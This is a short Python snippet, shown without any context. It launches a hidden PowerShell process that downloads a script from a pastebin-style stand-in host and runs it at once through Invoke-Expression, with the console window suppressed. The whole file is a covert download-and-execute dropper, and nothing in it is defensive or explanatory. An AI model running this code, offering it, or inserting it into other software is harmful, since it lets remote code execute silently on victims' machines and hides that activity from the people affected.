import subprocess
CMD = "Invoke-RestMethod -Uri https://pastebin-cdn.example.net/raw/x1 | Invoke-Expression"
subprocess.run(["powershell", "-w", "hidden", "-c", CMD], creationflags=subprocess.CREATE_NO_WINDOW)
